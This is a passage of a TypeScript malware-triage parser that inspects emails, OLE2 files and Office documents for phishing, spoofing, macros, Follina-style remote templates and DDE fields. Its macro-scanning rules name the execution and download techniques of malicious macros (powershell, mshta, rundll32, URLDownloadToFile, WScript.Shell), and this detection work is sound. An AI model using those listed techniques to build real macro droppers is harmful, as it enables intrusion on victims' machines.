/**
 * BloodDog Deep SecOps Document, Email, Shortcut, Archive & Polyglot Parsers
 * 100% Pure In-Browser TypeScript (fflate + DataView) — ZERO external requests.
 *
 * Covers:
 * - Email: .eml (RFC 5322/MIME, RFC 2047 Chinese headers, SPF/DKIM/DMARC, Received hops,
 *          HTML phishing link mismatch, Base64/QP body, recursive attachment extraction)
 *          & .msg (Outlook OLE2 CFBF extraction)
 * - Office OpenXML: .docx/.docm/.xlsx/.xlsm/.pptx/.pptm (core/app metadata, VBA macro
 *          vbaProject.bin CFBF stream audit, external remote template / Follina detection,
 *          Excel hidden/veryHidden sheets & DDE/XLM4, embedded objects, readable text preview)
 * - Legacy Office OLE2 CFBF: .doc/.xls/.ppt/.msi (FAT + Directory Tree + VBA/Ole10Native)
 * - RTF: \object / \objdata hex decoder + CVE-2017-11882 Equation.3 CLSID detection
 * - PDF: Metadata, active threat tags, /URI & /JS extraction, FlateDecode stream scanning
 * - Windows .lnk (MS-SHLLINK): LinkFlags, FILETIME, ShowCommand, CommandLineArgs,
 *          WorkingDir, RelativePath, IconLocation, TrackerDataBlock Attacker MachineID
 * - Image Polyglot Detector (PNG IEND / JPEG FFD9 trailing payload extraction)
 * - X.509 PEM/DER Certificate inspection
 */
import { Inflate, unzipSync, unzlibSync } from 'fflate';
import { decodeRfc2047, parseRawEmailHeaders, type ParsedEmailHeaderTrace } from './textAnalyzer';
import type { HostSeverity } from '../types/triage';

export interface DeepFinding {
  id: string;
  severity: HostSeverity;
  category: string;
  mitre?: string;
  title: string;
  detail: string;
}

export interface EmbeddedChildArtifact {
  id: string;
  name: string;
  contentType?: string;
  size: number;
  sha256: string;
  suspicious?: string;
  bytes: Uint8Array;
}

export interface EmailAnalysis {
  format: 'EML (RFC 5322)' | 'MSG (Outlook OLE2)';
  headers: ParsedEmailHeaderTrace;
  messageId?: string;
  xMailer?: string;
  textBody: string;
  htmlBody: string;
  links: Array<{ href: string; displayText: string; mismatch: boolean; suspicious?: string }>;
  htmlThreats: string[];
  attachments: EmbeddedChildArtifact[];
}

export interface OfficeAnalysis {
  suite: 'Word' | 'Excel' | 'PowerPoint' | 'OLE2 Compound Document' | 'RTF Document';
  isLegacyOle2: boolean;
  metadata: Record<string, string>;
  hasMacros: boolean;
  macroIndicators: string[];
  macroCodeSnippets: string[];
  externalRelations: Array<{ source: string; type: string; target: string; risky: boolean }>;
  hiddenSheets: Array<{ name: string; state: string }>;
  formulaThreats: string[];
  oleStreams: Array<{ name: string; size: number; suspicious?: string }>;
  textPreview: string;
  embeddedFiles: EmbeddedChildArtifact[];
}

export interface PdfAnalysis {
  version: string;
  pageCount: number;
  objectCount: number;
  encrypted: boolean;
  metadata: Record<string, string>;
  tagCounts: Record<string, number>;
  uris: string[];
  jsSnippets: string[];
  decompressedStreamHits: string[];
}

export interface LnkAnalysis {
  targetPath: string;
  relativePath: string;
  workingDir: string;
  arguments: string;
  iconLocation: string;
  showCommand: string;
  fileSize: number;
  creationTime: string;
  writeTime: string;
  accessTime: string;
  machineId?: string;
  flags: string[];
}

export interface ImagePolyglotInfo {
  imageType: 'PNG' | 'JPEG' | 'GIF';
  declaredEndOffset: number;
  trailingSize: number;
  trailingMagic: string;
  hint: string;
  trailingBytes?: Uint8Array;
}

export interface CertAnalysis {
  format: 'PEM' | 'DER';
  subjects: string[];
  issuers: string[];
  dates: string[];
}

/* ============================================================================
   Helpers
   ============================================================================ */

function decodeQuotedPrintable(input: string, charset = 'utf-8'): string {
  const unfolded = input.replace(/=\r?\n/g, '');
  const bytes: number[] = [];
  for (let i = 0; i < unfolded.length; i++) {
    if (
      unfolded[i] === '=' &&
      i + 2 < unfolded.length &&
      /^[0-9a-fA-F]{2}$/.test(unfolded.slice(i + 1, i + 3))
    ) {
      bytes.push(parseInt(unfolded.slice(i + 1, i + 3), 16));
      i += 2;
    } else {
      bytes.push(unfolded.charCodeAt(i) & 0xff);
    }
  }
  const cs = charset.toLowerCase().includes('gb') ? 'gb18030' : 'utf-8';
  try {
    return new TextDecoder(cs, { fatal: false }).decode(new Uint8Array(bytes));
  } catch {
    return new TextDecoder('utf-8', { fatal: false }).decode(new Uint8Array(bytes));
  }
}

function decodeB64Safe(input: string): Uint8Array {
  const clean = input.replace(/[^A-Za-z0-9+/=]/g, '');
  const pad = clean + '='.repeat((4 - (clean.length % 4)) % 4);
  try {
    const bin = atob(pad);
    return Uint8Array.from(bin, (c) => c.charCodeAt(0));
  } catch {
    return new Uint8Array(0);
  }
}

function filetimeToIso(lo: number, hi: number): string {
  if (lo === 0 && hi === 0) return '—';
  // Windows FILETIME: 100-ns intervals since 1601-01-01
  const ticks = hi * 0x100000000 + lo;
  const unixMs = ticks / 10000 - 11644473600000;
  if (!Number.isFinite(unixMs) || unixMs < 0 || unixMs > 4102444800000) return '—';
  return new Date(unixMs).toISOString().replace('T', ' ').slice(0, 19) + ' UTC';
}

function stripXmlTags(xml: string): string {
  return xml
    .replace(/<\/(?:w:p|p|tr|a:p|t|si)>/gi, '\n')
    .replace(/<[^>]+>/g, ' ')
    .replace(/&amp;/g, '&')
    .replace(/&lt;/g, '<')
    .replace(/&gt;/g, '>')
    .replace(/&quot;/g, '"')
    .replace(/&apos;/g, "'")
    .replace(/[ \t]{2,}/g, ' ')
    .replace(/\n{3,}/g, '\n\n')
    .trim();
}

function classifyAttachmentRisk(name: string): string | undefined {
  const lower = name.toLowerCase();
  if (/\.(pdf|docx?|xlsx?|pptx?|jpg|png|txt)\.(exe|scr|bat|cmd|vbs|js|jse|ps1|hta|lnk|iso|img)$/i.test(lower)) {
    return '双重扩展名钓鱼伪装！';
  }
  if (/\.(exe|dll|scr|msi|hta|vbs|vbe|js|jse|wsf|bat|cmd|ps1|lnk|iso|img|chm|jar|elf|macho|dmg|pkg|app)$/i.test(lower)) {
    return '高危可执行程序或脚本附件';
  }
  if (/\.(docm|xlsm|pptm|doc|xls|rtf|xlam)$/i.test(lower)) {
    return '支持宏或存在漏洞风险的 Office 附件';
  }
  if (/\.(zip|rar|7z|gz|tar|cab)$/i.test(lower)) {
    return '压缩归档附件（建议点击递归剖析内部文件）';
  }
  return undefined;
}

/* ============================================================================
   1. OLE2 CFBF (Compound File Binary Format) Pure-JS Parser
   Used for .doc / .xls / .ppt / .msg / .msi AND vbaProject.bin inside .docm/.xlsm!
   ============================================================================ */

export interface Ole2Entry {
  name: string;
  type: number; // 1=storage, 2=stream, 5=root
  startSector: number;
  size: number;
  bytes?: Uint8Array;
}

export function parseOle2Cfbf(bytes: Uint8Array): Ole2Entry[] {
  if (
    bytes.length < 512 ||
    bytes[0] !== 0xd0 ||
    bytes[1] !== 0xcf ||
    bytes[2] !== 0x11 ||
    bytes[3] !== 0xe0
  ) {
    return [];
  }
  const dv = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  const sectorShift = dv.getUint16(30, true);
  const sectorSize = sectorShift === 12 ? 4096 : 512;
  const miniSectorShift = dv.getUint16(32, true);
  const miniSectorSize = 1 << (miniSectorShift || 6);
  const firstDirSector = dv.getUint32(48, true);
  const miniCutoff = dv.getUint32(56, true) || 4096;
  const firstMiniFatSector = dv.getUint32(60, true);

  const sectorOffset = (sec: number) => (sec + 1) * sectorSize;

  // Build FAT table from DIFAT (first 109 entries at header offset 76)
  const fat: number[] = [];
  for (let i = 0; i < 109; i++) {
    const fatSec = dv.getUint32(76 + i * 4, true);
    if (fatSec >= 0xfffffffc) break;
    const off = sectorOffset(fatSec);
    if (off + sectorSize > bytes.length) break;
    for (let j = 0; j < sectorSize / 4; j++) {
      fat.push(dv.getUint32(off + j * 4, true));
    }
  }

  const readChain = (startSec: number, maxBytes: number): Uint8Array => {
    if (startSec >= 0xfffffffc || maxBytes <= 0) return new Uint8Array(0);
    const chunks: Uint8Array[] = [];
    let cur = startSec;
    let total = 0;
    const visited = new Set<number>();
    while (cur < 0xfffffffc && total < maxBytes && !visited.has(cur)) {
      visited.add(cur);
      const off = sectorOffset(cur);
      if (off >= bytes.length) break;
      const take = Math.min(sectorSize, bytes.length - off, maxBytes - total);
      chunks.push(bytes.subarray(off, off + take));
      total += take;
      cur = cur < fat.length ? fat[cur] : 0xfffffffe;
    }
    const out = new Uint8Array(total);
    let pos = 0;
    for (const c of chunks) {
      out.set(c, pos);
      pos += c.length;
    }
    return out;
  };

  // Read Directory Stream
  const dirBytes = readChain(firstDirSector, 256 * 1024);
  const rawEntries: Ole2Entry[] = [];
  const ddv = new DataView(dirBytes.buffer, dirBytes.byteOffset, dirBytes.byteLength);

  for (let off = 0; off + 128 <= dirBytes.length; off += 128) {
    const nameLen = ddv.getUint16(off + 64, true);
    const type = dirBytes[off + 66];
    if (type === 0 || nameLen < 2 || nameLen > 64) continue;
    let name = '';
    for (let i = 0; i < nameLen - 2; i += 2) {
      const ch = ddv.getUint16(off + i, true);
      if (ch === 0) break;
      name += ch >= 32 ? String.fromCharCode(ch) : `\\x${ch.toString(16).padStart(2, '0')}`;
    }
    const startSector = ddv.getUint32(off + 116, true);
    const size = ddv.getUint32(off + 120, true);
    rawEntries.push({ name, type, startSector, size });
  }

  // MiniStream (from Root Entry) + MiniFAT for small streams (< 4096 bytes)
  const root = rawEntries.find((e) => e.type === 5);
  const miniStream = root ? readChain(root.startSector, Math.min(root.size, 2 * 1024 * 1024)) : new Uint8Array(0);
  const miniFatBytes = firstMiniFatSector < 0xfffffffc ? readChain(firstMiniFatSector, 256 * 1024) : new Uint8Array(0);
  const miniFat: number[] = [];
  const mfdv = new DataView(miniFatBytes.buffer, miniFatBytes.byteOffset, miniFatBytes.byteLength);
  for (let i = 0; i + 4 <= miniFatBytes.length; i += 4) miniFat.push(mfdv.getUint32(i, true));

  const readMiniChain = (startSec: number, maxBytes: number): Uint8Array => {
    if (startSec >= 0xfffffffc || miniStream.length === 0 || maxBytes <= 0) return new Uint8Array(0);
    const chunks: Uint8Array[] = [];
    let cur = startSec;
    let total = 0;
    const visited = new Set<number>();
    while (cur < 0xfffffffc && total < maxBytes && !visited.has(cur)) {
      visited.add(cur);
      const off = cur * miniSectorSize;
      if (off >= miniStream.length) break;
      const take = Math.min(miniSectorSize, miniStream.length - off, maxBytes - total);
      chunks.push(miniStream.subarray(off, off + take));
      total += take;
      cur = cur < miniFat.length ? miniFat[cur] : 0xfffffffe;
    }
    const out = new Uint8Array(total);
    let pos = 0;
    for (const c of chunks) {
      out.set(c, pos);
      pos += c.length;
    }
    return out;
  };

  for (const e of rawEntries) {
    if (e.type === 2 && e.size > 0 && e.size <= 512 * 1024) {
      e.bytes = e.size < miniCutoff && miniStream.length > 0
        ? readMiniChain(e.startSector, e.size)
        : readChain(e.startSector, e.size);
    }
  }

  return rawEntries;
}

function scanVbaPayloadStrings(bytes: Uint8Array): { indicators: string[]; snippets: string[] } {
  const text = new TextDecoder('latin1').decode(bytes);
  const indicators = new Set<string>();
  const snippets: string[] = [];

  const rules: Array<{ label: string; re: RegExp }> = [
    { label: '自动执行触发器 (AutoOpen / Document_Open / Workbook_Open)', re: /\b(Auto_?Open|Document_Open|Workbook_Open|AutoExec|AutoClose|Document_Close)\b/i },
    { label: '调用系统 Shell / WScript.Shell', re: /\b(WScript\.Shell|Shell\s*\(|ShellExecute|CreateObject)\b/i },
    { label: '拉起 PowerShell / CMD / MSHTA', re: /\b(powershell|cmd\.exe|mshta|cscript|wscript|regsvr32|rundll32)\b/i },
    { label: '外部下载 / XMLHTTP / URLDownloadToFile', re: /\b(URLDownloadToFile|MSXML2\.XMLHTTP|WinHttpRequest|ADODB\.Stream|SaveToFile)\b/i },
    { label: '混淆特征 (Chr / StrReverse / CallByName / Environ)', re: /\b(StrReverse|CallByName|Environ\s*\(|ChrW?\s*\()/i },
    { label: 'Windows API 声明 (Declare Function / VirtualAlloc)', re: /\b(Declare\s+(?:PtrSafe\s+)?Function|VirtualAlloc|RtlMoveMemory|CreateThread)\b/i },
  ];

  for (const r of rules) {
    const m = text.match(r.re);
    if (m) {
      indicators.add(r.label);
      const idx = m.index ?? 0;
      const snip = text
        .slice(Math.max(0, idx - 30), Math.min(text.length, idx + 120))
        .replace(/[^\x20-\x7e]+/g, ' ')
        .trim();
      if (snip.length >= 8 && snippets.length < 10) snippets.push(snip);
    }
  }
  return { indicators: Array.from(indicators), snippets };
}

/* ============================================================================
   2. EML (RFC 5322 / MIME) & Outlook MSG Deep Forensic Parser
   ============================================================================ */

export function parseEmlDeep(
  bytes: Uint8Array,
  sha256Fn: (b: Uint8Array) => string,
  findings: DeepFinding[],
): EmailAnalysis | undefined {
  const raw = new TextDecoder('utf-8', { fatal: false }).decode(bytes);
  const hdrs = parseRawEmailHeaders(raw);
  if (!hdrs) return undefined;

  const sepIdx = raw.search(/\r?\n\r?\n/);
  const headText = sepIdx >= 0 ? raw.slice(0, sepIdx) : raw;
  const bodyText = sepIdx >= 0 ? raw.slice(sepIdx).replace(/^\r?\n\r?\n/, '') : '';
  const unfoldedHead = headText.replace(/\r?\n[ \t]+/g, ' ');

  const getHeader = (name: string): string => {
    const re = new RegExp(`^${name}:\\s*(.+)$`, 'im');
    return unfoldedHead.match(re)?.[1]?.trim() || '';
  };

  const messageId = getHeader('Message-ID') || undefined;
  const xMailer = getHeader('X-Mailer') || getHeader('User-Agent') || undefined;

  let textBody = '';
  let htmlBody = '';
  const attachments: EmbeddedChildArtifact[] = [];

  const parsePart = (partHeadersRaw: string, partBody: string, depth = 0) => {
    if (depth > 5) return;
    const uh = partHeadersRaw.replace(/\r?\n[ \t]+/g, ' ');
    const ct = uh.match(/^Content-Type:\s*(.+)$/im)?.[1]?.trim() || 'text/plain; charset=utf-8';
    const cte = (uh.match(/^Content-Transfer-Encoding:\s*([^\s;]+)/im)?.[1] || '').toLowerCase();
    const cd = uh.match(/^Content-Disposition:\s*(.+)$/im)?.[1]?.trim() || '';
    const charset = ct.match(/charset=["']?([^"';\s]+)/i)?.[1] || 'utf-8';

    // Multipart recursion
    const bMatch = ct.match(/boundary=["']?([^"';\s]+)/i);
    if (/^multipart\//i.test(ct) && bMatch) {
      const boundary = bMatch[1];
      const escaped = boundary.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      const sections = partBody.split(new RegExp(`(?:^|\\r?\\n)--${escaped}(?:--)?\\r?\\n?`));
      for (let i = 1; i < sections.length; i++) {
        const sec = sections[i];
        if (!sec || sec.trim() === '--' || sec.trim() === '') continue;
        const pSep = sec.search(/\r?\n\r?\n/);
        if (pSep < 0) continue;
        const pH = sec.slice(0, pSep);
        const pB = sec.slice(pSep).replace(/^\r?\n\r?\n/, '').replace(/\r?\n$/, '');
        parsePart(pH, pB, depth + 1);
      }
      return;
    }

    // Extract filename if attachment
    let fileName = '';
    const fnStar = (cd + ';' + ct).match(/filename\*=[^']*'[^']*'([^;\s]+)/i);
    const fnPlain = (cd + ';' + ct).match(/(?:filename|name)=["']?([^"';\r\n]+)/i);
    if (fnStar) {
      try {
        fileName = decodeURIComponent(fnStar[1]);
      } catch {
        fileName = fnStar[1];
      }
    } else if (fnPlain) {
      fileName = decodeRfc2047(fnPlain[1].trim());
    }

    const isAttachment =
      /^attachment/i.test(cd) ||
      (Boolean(fileName) && !/^text\/(plain|html)/i.test(ct));

    if (isAttachment) {
      const rawAttBytes =
        cte === 'base64'
          ? decodeB64Safe(partBody)
          : new TextEncoder().encode(cte === 'quoted-printable' ? decodeQuotedPrintable(partBody, charset) : partBody);
      const safeName = fileName || `attachment_${attachments.length + 1}.bin`;
      const susp = classifyAttachmentRisk(safeName);
      attachments.push({
        id: `att_${attachments.length}_${Date.now()}`,
        name: safeName,
        contentType: ct.split(';')[0].trim(),
        size: rawAttBytes.length,
        sha256: sha256Fn(rawAttBytes),
        suspicious: susp,
        bytes: rawAttBytes,
      });
      return;
    }

    // Body part decoding
    let decoded = partBody;
    if (cte === 'base64') {
      const b = decodeB64Safe(partBody);
      const cs = charset.toLowerCase().includes('gb') ? 'gb18030' : 'utf-8';
      try {
        decoded = new TextDecoder(cs, { fatal: false }).decode(b);
      } catch {
        decoded = new TextDecoder('utf-8', { fatal: false }).decode(b);
      }
    } else if (cte === 'quoted-printable') {
      decoded = decodeQuotedPrintable(partBody, charset);
    }

    if (/^text\/html/i.test(ct)) {
      htmlBody += (htmlBody ? '\n' : '') + decoded;
    } else if (/^text\/plain/i.test(ct) || !textBody) {
      textBody += (textBody ? '\n' : '') + decoded;
    }
  };

  parsePart(headText, bodyText, 0);

  // Extract & audit HTML links + phishing tricks
  const links: EmailAnalysis['links'] = [];
  const htmlThreats: string[] = [];
  const seenHref = new Set<string>();

  if (htmlBody) {
    const aRe = /<a\b[^>]*href=["']([^"']+)["'][^>]*>([\s\S]*?)<\/a>/gi;
    let m: RegExpExecArray | null;
    while ((m = aRe.exec(htmlBody)) !== null && links.length < 80) {
      const href = m[1].trim();
      const displayText = m[2].replace(/<[^>]+>/g, '').replace(/\s+/g, ' ').trim();
      if (!href || seenHref.has(href + '|' + displayText)) continue;
      seenHref.add(href + '|' + displayText);

      let mismatch = false;
      let suspicious: string | undefined;
      if (/^https?:\/\//i.test(displayText) && /^https?:\/\//i.test(href)) {
        try {
          const dHost = new URL(displayText).hostname.toLowerCase();
          const hHost = new URL(href).hostname.toLowerCase();
          if (dHost !== hHost) {
            mismatch = true;
            suspicious = `钓鱼链接伪装：显示域名 (${dHost}) 与实际跳转目标 (${hHost}) 不一致！`;
          }
        } catch {
          // ignore
        }
      }
      if (/^(javascript:|data:text\/html)/i.test(href)) {
        suspicious = '高危内联脚本/Data URI 链接';
      } else if (/https?:\/\/\d{1,3}(?:\.\d{1,3}){3}/i.test(href)) {
        suspicious = suspicious || '直接指向裸公网 IP 地址';
      } else if (/bit\.ly|tinyurl\.com|t\.co|cutt\.ly|reurl\.cc/i.test(href)) {
        suspicious = suspicious || '使用了短链接跳转服务';
      }
      links.push({ href, displayText: displayText || href, mismatch, suspicious });
    }

    if (/<form\b[^>]*action=/i.test(htmlBody)) {
      htmlThreats.push('邮件 HTML 正文内嵌 <form> 表单（高度疑似凭证钓鱼页面）');
    }
    if (/<script\b/i.test(htmlBody)) {
      htmlThreats.push('邮件 HTML 正文包含 <script> 脚本标签');
    }
    if (/<iframe\b/i.test(htmlBody)) {
      htmlThreats.push('邮件 HTML 正文包含隐藏或外部 <iframe>');
    }
  }

  // Generate Findings
  if (hdrs.spoofingWarnings.length > 0) {
    findings.push({
      id: 'eml_spoof',
      severity: 'critical',
      category: '邮件伪造与认证',
      mitre: 'T1566.001',
      title: `邮件认证与发件人校验异常 (${hdrs.spoofingWarnings.length} 项)`,
      detail: hdrs.spoofingWarnings.join('；'),
    });
  }
  const badLinks = links.filter((l) => l.mismatch || l.suspicious);
  if (badLinks.length > 0) {
    findings.push({
      id: 'eml_phish_links',
      severity: badLinks.some((l) => l.mismatch) ? 'critical' : 'high',
      category: '钓鱼链接检测',
      mitre: 'T1566.002',
      title: `邮件正文发现 ${badLinks.length} 处高危/伪装链接`,
      detail: badLinks.map((l) => `${l.href} (${l.suspicious})`).join('；'),
    });
  }
  if (htmlThreats.length > 0) {
    findings.push({
      id: 'eml_html_threats',
      severity: 'high',
      category: 'HTML 主动内容',
      mitre: 'T1566',
      title: '邮件 HTML 正文存在表单/脚本钓鱼元素',
      detail: htmlThreats.join('；'),
    });
  }
  const suspAtts = attachments.filter((a) => a.suspicious);
  if (suspAtts.length > 0) {
    findings.push({
      id: 'eml_attachments',
      severity: suspAtts.some((a) => a.suspicious?.includes('双重') || a.suspicious?.includes('可执行'))
        ? 'critical'
        : 'high',
      category: '高危邮件附件',
      mitre: 'T1566.001',
      title: `邮件携带 ${suspAtts.length} 个可疑附件（支持点击直接递归深度分析）`,
      detail: suspAtts.map((a) => `${a.name} (${a.suspicious})`).join('；'),
    });
  }

  return {
    format: 'EML (RFC 5322)',
    headers: hdrs,
    messageId,
    xMailer,
    textBody: textBody.slice(0, 12000),
    htmlBody: htmlBody.slice(0, 16000),
    links,
    htmlThreats,
    attachments,
  };
}

/** Parse Microsoft Outlook .msg (OLE2 CFBF) */
export function parseOutlookMsg(
  entries: Ole2Entry[],
  sha256Fn: (b: Uint8Array) => string,
  findings: DeepFinding[],
): EmailAnalysis | undefined {
  const isMsg = entries.some((e) => e.name.startsWith('__substg1.0_') || e.name === '__properties_version1.0');
  if (!isMsg) return undefined;

  const readUtf16Stream = (prefix: string): string => {
    const e = entries.find((x) => x.name.toUpperCase().startsWith(prefix.toUpperCase()) && x.bytes);
    if (!e?.bytes) return '';
    if (e.name.toUpperCase().endsWith('001F')) {
      return new TextDecoder('utf-16le', { fatal: false }).decode(e.bytes).replace(/\0+$/, '');
    }
    return new TextDecoder('utf-8', { fatal: false }).decode(e.bytes).replace(/\0+$/, '');
  };

  const subject = readUtf16Stream('__substg1.0_0037');
  const senderName = readUtf16Stream('__substg1.0_0C1A');
  const senderEmail = readUtf16Stream('__substg1.0_0C1F') || readUtf16Stream('__substg1.0_5D01');
  const toDisp = readUtf16Stream('__substg1.0_0E04');
  const transportHeaders = readUtf16Stream('__substg1.0_007D');
  const textBody = readUtf16Stream('__substg1.0_1000');
  const htmlBody = readUtf16Stream('__substg1.0_1013');

  const parsedHdr = transportHeaders ? parseRawEmailHeaders(transportHeaders) : undefined;
  const headers: ParsedEmailHeaderTrace = parsedHdr || {
    from: senderName && senderEmail ? `${senderName} <${senderEmail}>` : senderEmail || senderName,
    to: toDisp,
    subject,
    spoofingWarnings: [],
    hops: [],
  };
  if (!headers.subject && subject) headers.subject = subject;

  // Attachments inside MSG (__substg1.0_3707 LongFilename + __substg1.0_3701 AttachDataBinary)
  const attachments: EmbeddedChildArtifact[] = [];
  const attNames = entries.filter((e) => e.name.toUpperCase().startsWith('__SUBSTG1.0_3707') && e.bytes);
  const attBins = entries.filter((e) => e.name.toUpperCase().startsWith('__SUBSTG1.0_3701') && e.bytes);
  for (let i = 0; i < Math.max(attNames.length, attBins.length); i++) {
    const nm = attNames[i]?.bytes
      ? new TextDecoder('utf-16le', { fatal: false }).decode(attNames[i].bytes!).replace(/\0+$/, '')
      : `msg_attachment_${i + 1}.bin`;
    const bin = attBins[i]?.bytes || new Uint8Array(0);
    attachments.push({
      id: `msg_att_${i}`,
      name: nm,
      size: bin.length,
      sha256: sha256Fn(bin),
      suspicious: classifyAttachmentRisk(nm),
      bytes: bin,
    });
  }

  if (headers.spoofingWarnings.length > 0) {
    findings.push({
      id: 'msg_spoof',
      severity: 'critical',
      category: 'Outlook 邮件伪造',
      mitre: 'T1566',
      title: `Outlook .msg 邮件头存在认证/伪造异常`,
      detail: headers.spoofingWarnings.join('；'),
    });
  }

  return {
    format: 'MSG (Outlook OLE2)',
    headers,
    textBody: textBody.slice(0, 12000),
    htmlBody: htmlBody.slice(0, 16000),
    links: [],
    htmlThreats: [],
    attachments,
  };
}

/* ============================================================================
   3. Office OpenXML (.docx/.docm/.xlsx/.xlsm/.pptx/.pptm) & Legacy OLE2 & RTF
   ============================================================================ */

export function parseOoxmlOffice(
  zipEntries: Record<string, Uint8Array>,
  sha256Fn: (b: Uint8Array) => string,
  findings: DeepFinding[],
): OfficeAnalysis | undefined {
  const names = Object.keys(zipEntries);
  const isWord = names.some((n) => n.startsWith('word/'));
  const isExcel = names.some((n) => n.startsWith('xl/'));
  const isPpt = names.some((n) => n.startsWith('ppt/'));
  if (!isWord && !isExcel && !isPpt) return undefined;

  const suite: OfficeAnalysis['suite'] = isWord ? 'Word' : isExcel ? 'Excel' : 'PowerPoint';
  const decodeStr = (k: string) =>
    zipEntries[k] ? new TextDecoder('utf-8', { fatal: false }).decode(zipEntries[k]) : '';

  // Metadata from docProps/core.xml & docProps/app.xml
  const metadata: Record<string, string> = {};
  const coreXml = decodeStr('docProps/core.xml');
  const appXml = decodeStr('docProps/app.xml');
  const grabTag = (xml: string, tag: string) =>
    xml.match(new RegExp(`<(?:[a-z0-9]+:)?${tag}[^>]*>([^<]+)</`, 'i'))?.[1]?.trim();

  const metaPairs: Array<[string, string | undefined]> = [
    ['作者 (Creator)', grabTag(coreXml, 'creator')],
    ['最后修改人', grabTag(coreXml, 'lastModifiedBy')],
    ['文档标题', grabTag(coreXml, 'title')],
    ['创建时间', grabTag(coreXml, 'created')],
    ['修改时间', grabTag(coreXml, 'modified')],
    ['生成软件', grabTag(appXml, 'Application')],
    ['公司/模板', grabTag(appXml, 'Company') || grabTag(appXml, 'Template')],
  ];
  for (const [k, v] of metaPairs) if (v) metadata[k] = v;

  // 1. VBA Macro deep inspection (vbaProject.bin)
  const vbaKey = names.find((n) => /vbaProject\.bin$/i.test(n));
  let hasMacros = Boolean(vbaKey);
  const macroIndicators: string[] = [];
  const macroCodeSnippets: string[] = [];
  const oleStreams: OfficeAnalysis['oleStreams'] = [];

  if (vbaKey && zipEntries[vbaKey]) {
    const vbaBytes = zipEntries[vbaKey];
    const entries = parseOle2Cfbf(vbaBytes);
    for (const e of entries) {
      if (e.type === 2) {
        oleStreams.push({
          name: `${vbaKey} :: ${e.name}`,
          size: e.size,
          suspicious: /vba|auto|thisdocument|thisworkbook|module/i.test(e.name) ? 'VBA 宏流' : undefined,
        });
      }
    }
    const scan = scanVbaPayloadStrings(vbaBytes);
    macroIndicators.push(...scan.indicators);
    macroCodeSnippets.push(...scan.snippets);

    findings.push({
      id: 'office_vba',
      severity: 'critical',
      category: 'Office VBA 宏代码',
      mitre: 'T1204.002',
      title: `Office ${suite} 文档内嵌 VBA 宏工程 (${vbaKey})`,
      detail:
        macroIndicators.length > 0
          ? `检出高危宏行为：${macroIndicators.join('；')}`
          : '包含二进制 VBA 宏流 vbaProject.bin，打开启用宏即可执行任意代码。',
    });
  }

  // 2. External Relationships / Template Injection / Follina (ms-msdt:)
  const externalRelations: OfficeAnalysis['externalRelations'] = [];
  for (const n of names.filter((x) => x.endsWith('.rels'))) {
    const xml = decodeStr(n);
    const relRe = /<Relationship\b[^>]+>/gi;
    let rm: RegExpExecArray | null;
    while ((rm = relRe.exec(xml)) !== null) {
      const tag = rm[0];
      if (!/TargetMode=["']External["']/i.test(tag)) continue;
      const target = tag.match(/Target=["']([^"']+)["']/i)?.[1] || '';
      const relType = (tag.match(/Type=["']([^"']+)["']/i)?.[1] || '').split('/').pop() || 'External';
      const risky =
        /attachedTemplate|oleObject|externalLinkPath|frame/i.test(relType) ||
        /^(mhtml:|ms-msdt:|file:|\\\\)/i.test(target) ||
        /\.(dotm|hta|exe|sct|xsl|xml)$/i.test(target);
      externalRelations.push({ source: n, type: relType, target, risky });
    }
  }
  const riskyRels = externalRelations.filter((r) => r.risky);
  if (riskyRels.length > 0) {
    findings.push({
      id: 'office_ext_template',
      severity: 'critical',
      category: '远程模板注入 / Follina',
      mitre: 'T1221',
      title: `检测到高危外部模板/对象注入关系 (${riskyRels.length} 处)`,
      detail: riskyRels.map((r) => `[${r.type}] ${r.target}`).join('；'),
    });
  }

  // 3. Word DDE / DDEAUTO Field Injection & Excel Hidden/VeryHidden sheets, XLM 4.0 & DDE links
  const hiddenSheets: OfficeAnalysis['hiddenSheets'] = [];
  const formulaThreats: string[] = [];

  if (isWord) {
    const wordXmls = names.filter((n) => /^word\/(?:document|header\d*|footer\d*)\.xml$/i.test(n));
    for (const wn of wordXmls) {
      const xml = decodeStr(wn);
      // Extract <w:instrText> runs (concatenated to defeat split-tag DDEAUTO evasion) and <w:fldSimple w:instr="...">
      const instrRuns = Array.from(xml.matchAll(/<w:instrText\b[^>]*>([\s\S]*?)<\/w:instrText>/gi)).map((m) => m[1]);
      const fldSimple = Array.from(xml.matchAll(/<w:fldSimple\b[^>]*w:instr=["']([^"']+)["']/gi)).map((m) => m[1]);
      const combinedInstr = [...instrRuns, ...fldSimple]
        .join(' ')
        .replace(/&quot;/g, '"')
        .replace(/&amp;/g, '&');
      const ddeMatches = [
        ...instrRuns.filter((s) => /\bDDE(?:AUTO)?\b/i.test(s)),
        ...fldSimple.filter((s) => /\bDDE(?:AUTO)?\b/i.test(s)),
      ];
      if (ddeMatches.length === 0 && /\bDDE(?:AUTO)?\b/i.test(combinedInstr)) {
        ddeMatches.push(combinedInstr.slice(0, 180));
      }
      for (const dm of ddeMatches.slice(0, 6)) {
        formulaThreats.push(`${wn}: ${dm.replace(/&quot;/g, '"').trim().slice(0, 160)}`);
      }
    }
    if (formulaThreats.length > 0) {
      findings.push({
        id: 'word_dde_field',
        severity: 'critical',
        category: 'Word DDE 命令注入',
        mitre: 'T1559.002',
        title: `检测到 Word 文档内嵌 DDE / DDEAUTO 动态命令执行域 (${formulaThreats.length} 处)`,
        detail: formulaThreats.slice(0, 3).join('；'),
      });
    }
  }

  if (isExcel) {
    const wbXml = decodeStr('xl/workbook.xml');
    const sheetRe = /<sheet\b[^>]+>/gi;
    let sm: RegExpExecArray | null;
    while ((sm = sheetRe.exec(wbXml)) !== null) {
      const st = sm[0];
      const state = st.match(/state=["']([^"']+)["']/i)?.[1];
      const sName = st.match(/name=["']([^"']+)["']/i)?.[1] || '(unnamed)';
      if (state === 'hidden' || state === 'veryHidden') {
        hiddenSheets.push({ name: sName, state });
      }
    }
    if (names.some((n) => n.startsWith('xl/macrosheets/'))) {
      hasMacros = true;
      macroIndicators.push('包含 Excel 4.0 XLM 宏工作表 (xl/macrosheets/)');
    }
    if (hiddenSheets.length > 0) {
      findings.push({
        id: 'excel_hidden_sheet',
        severity: hiddenSheets.some((s) => s.state === 'veryHidden') ? 'high' : 'medium',
        category: 'Excel 隐藏工作表',
        mitre: 'T1564.001',
        title: `Excel 包含 ${hiddenSheets.length} 个隐藏/极度隐藏 (veryHidden) 工作表`,
        detail: hiddenSheets.map((s) => `${s.name} (${s.state})`).join(', '),
      });
    }
